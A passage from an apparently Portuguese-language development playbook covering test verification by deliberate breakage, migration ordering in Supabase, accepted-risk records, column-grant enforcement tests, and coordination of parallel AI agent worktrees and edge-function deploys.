  pode quebrar a prova antiga (e isso é útil).

### 10.3 Conta estragada de propósito (prova que o teste pega)

Em teste de dinheiro ou de trava: numa **cópia** (ou no bloco), **estrague a conta que o teste protege** (troque `+` por
`-`, tire o arredondamento, remova o `where` da trava) e veja o teste **falhar**. Se continuar verde, o teste não
protege nada. Registre: "estraguei X, o teste T falhou". Exemplo: a trava da multa foi trocada por "sempre zero" e a
prova da desistência acusou a diferença de R$ 300,00.

### 10.4 Várias conversas trabalhando no mesmo projeto

- **Uma conversa revisa e documenta;** as outras corrigem. Quem revisa não é quem escreveu a correção.
- **Produção, uma etapa de cada vez.** Cada envio de código publica **todas** as telas juntas: uma etapa meio pronta
  vai junto. Antes de cada etapa em produção: a anterior conferida e a revisão feita.
- **Migrações de etapas paralelas:** a ordem dos números pode não fechar (a etapa 3 foi aplicada antes da 2). Aplique
  **por bloco** (a migração pelo SQL direto + `migration repair --status applied`) quando o `db push` quiser aplicar
  tudo em ordem e arrastaria o que ainda não foi revisado. Confira sempre o `--dry-run`.
- **Commit só dos seus arquivos** (Parte 5.9): arquivo mexido por duas conversas é conferido linha a linha.
- **Troca de texto de função viva** (G8): substitua o trecho exato e recuse se não existir ou aparecer duas vezes.

### 10.5 Risco aceito

Registre sempre com: o achado, o exemplo, **o que segura** (a trilha, a confirmação que o cliente recebe), **a trava
de verdade que ficou de fora** (ex.: um código de 6 números enviado ao WhatsApp do cliente na hora de assinar), a
**data** e **as palavras do dono**. Revise na próxima rodada.

### 10.6 Trava que impede a falha de voltar

Toda correção de permissão por coluna ganha um **teste que lê as migrações** (`scripts/trava-colunas-com-grant.test.ts`):
coluna nova sem `grant select (coluna)` na mesma migração, ou `grant` da tabela inteira, **quebra o teste**. É a trava
que impede que um desenvolvedor, meses depois, devolva o segredo à tela sem perceber.

### 10.7 Agentes em paralelo e a publicação (lições da 2ª metade da rodada)

- **Cópias de trabalho dos agentes** (`git worktree`, ex.: `.claude/worktrees/`) têm o projeto inteiro. Sem excluir essa
  pasta, o executor de testes roda os testes delas também (às vezes de dias atrás) e acusa falhas que não são do código
  de agora. Exclua a pasta na configuração (`exclude: [...configDefaults.exclude, '.claude/**']`) e apague as cópias no
  fim (`git worktree remove` + `git branch -d`; o `-d` recusa ramo que não entrou na principal).
- **Juntar o trabalho dos agentes** numa cópia limpa fora da pasta principal: um pacote (`git diff --binary`) por agente,
  aplicado em sequência com `git apply --3way`; o conflito aparece no arquivo que dois agentes tocaram.
- **Agente não roda prova que escreve:** ele monta a migração e a prova; quem coordena roda "antes" (falha) e "depois"
  (passa) e aplica.
- **Número da migração:** migração de agente com número **menor** que uma já aplicada é recusada pelo `db push`
  ("inserted before the last migration"): renumere para depois da última, e troque o número nos textos que a citam.
- **Duas conversas com migrações pendentes:** no banco de produção aplique só as suas (copie a pasta de migrações para
  um lugar temporário sem as da outra, ou use um filtro), sempre conferindo o `--dry-run`.
- **Função de borda mexida por duas conversas:** em teste, publique da pasta com as duas partes (para não apagar a
  versão da outra); em produção, publique da cópia limpa (só a sua). Commit com só as suas linhas
  (`git hash-object -w` da versão "último commit + as suas linhas" e `git update-index --cacheinfo`).
- **CLI novo do Supabase** pede confirmação para publicar: `functions deploy <nome> --project-ref <ref> --yes`, uma por
  vez (vários nomes de uma vez podem falhar), sempre com o alvo escrito.
- **Funções que não mudaram mas usam um arquivo compartilhado que mudou** também precisam ser publicadas: procure quem
  importa cada arquivo de `_shared/` alterado.
- **Bateria de testes com a máquina carregada** dá falsos negativos por tempo esgotado (numa rodada: 135 falhas viraram
  2 de verdade ao repetir com a máquina folgada). Leia a lista (`--reporter=json`) antes de corrigir qualquer coisa.
- **Arquivo acima do teto de linhas não cresce:** a lógica nova vai para um arquivo próprio ao lado
  (`limites.ts`, `limite-midias.ts`) e o arquivo grande só ganha a chamada; testes "de texto" que conferem a ordem
  das chamadas passam a ler os dois arquivos.
